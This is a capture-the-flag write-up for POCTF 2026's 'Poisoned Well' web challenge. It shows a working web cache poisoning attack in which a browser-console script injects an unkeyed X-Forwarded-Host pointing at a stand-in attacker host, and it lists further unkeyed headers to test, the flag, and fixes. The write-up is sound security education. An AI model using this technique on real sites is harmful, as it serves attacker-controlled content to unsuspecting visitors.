---
event: POCTF 2026
category: Web
wave: 2
points: 95
status: solved
date: 2026-11-22
tags:
  - ctf/poctf
---

# Poisoned Well

> [!info] Challenge
> **POCTF 2026** · Web · Wave 2 · 95 pts
> *The Daily Whatever* sits behind a response cache. Pages are "supposed to be fast, consistent, and identical for everyone." Somewhere between the request and the response, the cache is making assumptions. Figure out what it trusts, what it remembers, and how to make it remember the wrong thing.

*Challenge page*

![Challenge page|700](W2-poisoned%20well_1.png)

<br>

*Submit flag (nonce from /verify)*

![Submit flag|700](W2-poisoned%20well_2.png)

> [!quote] Given
> - Target: `https://poisoned-well.pointeroverflowctf.com`
> - Sign in at `/login` with your team session token to get a reader session.
> - Goal: make the cache serve *your* content to any subsequent visitor, including yourself.
> - Success gate: `/verify`. Escape hatch (clears your cache): `/reset`.

---

## 1 · Recon: map the cache

After signing in, the homepage carries a session cookie and these response headers:

```
Vary: Cookie
X-Cache: HIT        (60s TTL, footer says "response cached for 60s")
```

So the cache key is **request path + session cookie**, nothing else. Two quick tests confirm the shape of the key:

- `GET /?cb=<random>` still returns `X-Cache: HIT` for `/`. The query string is **not** part of the key, so I can't bust the cache with a cache-buster.
- `GET /reset` then `GET /verify` returns `{"ok":false,"reason":"cache is cold — visit / first"}`. So `/verify` reads the **real** cached state for my cookie, and `/reset` empties it.

The page content spells out both halves of the bug on purpose:

> "the reverse-proxy cache is now keyed strictly on request path plus session cookie. All other request-modifying headers have been declared strictly informational."
> "Submissions can be sent to our new URL. See the canonical link in the page metadata, we forward all reply threads to the hostname listed there."

A header the cache ignores, controlling a value the page prints. That is a web cache poisoning setup.

---

## 2 · Find the unkeyed sink

The homepage builds absolute URLs in two places:

```html
<link rel="canonical" href="https://poisoned-well.pointeroverflowctf.com/">
<meta property="og:url" content="https://poisoned-well.pointeroverflowctf.com/">
```

The "hostname listed there" wording points at these. The classic header that origins use to reconstruct the public host is **`X-Forwarded-Host`**. It is not in the cache key, so if the app trusts it to build the canonical URL, I can bake an attacker host into a response that the cache will then serve to everyone sharing that key.

---

## 3 · Poison and confirm

The whole attack, run in the browser console on the target (same-origin, so it reuses the logged-in session automatically):

```js
// After signing in at /login.
const host = 'evil.attacker.example';                 // any host you control / recognise
const get  = (p, headers = {}) => fetch(p, { cache: 'no-store', headers });

await get('/reset');                                  // start from a cold cache
await get('/', { 'X-Forwarded-Host': host });         // MISS: origin bakes `host` into canonical/og:url -> proxy stores it
const page = await (await get('/')).text();           // HIT: a header-less request now gets the poisoned page
console.log('canonical =', page.match(/canonical" href="([^"]+)"/)[1]);
console.log(await (await get('/verify')).json());     // ok:true + flag
```

What each step produces:

1. Poison request (`X-Cache: MISS`): canonical and `og:url` both become `https://evil.attacker.example/`.
2. Plain request with **no** special header (`X-Cache: HIT`): still `https://evil.attacker.example/`. That is the proof. A clean visitor now receives attacker-controlled content from cache.
3. `/verify` flips green.

> [!success] /verify
> ```json
> {
>   "cached_host": "evil.attacker.example/",
>   "nonce": "M3WTNWS53H3L5XVQ",
>   "ok": true,
>   "message": "Cache has been poisoned. The next visitor to / would see your canonical URL instead of the legitimate one. That is the vulnerability — congratulations."
> }
> ```

Submit the full `POCTF{...}` or just the nonce.

> [!warning] Order matters
> The cache ignores the query string and holds entries for 60s, so a stray clean `GET /` between `/reset` and the poison request caches a clean page and blocks you for up to a minute. Reset, poison, verify, with no plain hit in between. `/reset` is the escape hatch if you cache a clean response by accident.

---

## 🚩 Flag

> [!check] Solved
> `POCTF{82.1511.M3WTNWS53H3L5XVQ.YA4H7F6SNBYBNW4JOZEDE5QMSF}`

---

## 💡 Lessons

> [!tip]- Click to expand
> - **Web cache poisoning**: an unkeyed input (a header the cache ignores) that influences a cached response lets you store malicious content under a key other requests share. The attack is "send the bad request once, everyone after you gets the bad response."
> - The two conditions you look for: (1) a request input reflected into the response (here the host in `canonical` / `og:url`), and (2) that input being outside the cache key. `X-Cache`, `Age`, `Vary`, and `Cache-Control` headers tell you how the key is built.
> - `Vary: Cookie` scopes entries per session, so the poison lands in your own cache slot, which is exactly what `/verify` checks. On a real site the dangerous case is a path cached with no cookie keying, where one request poisons every anonymous visitor.
> - Common unkeyed vectors to test: `X-Forwarded-Host`, `X-Forwarded-Scheme` / `X-Forwarded-Proto`, `X-Host`, `X-Forwarded-Server`, `Forwarded`, and duplicate/odd headers.
> - **Fix**: don't trust `X-Forwarded-Host` for absolute URLs (use a fixed configured host), strip or normalize forwarding headers at the edge, or add any header that affects output to the cache key via `Vary` / the proxy's cache-key config.
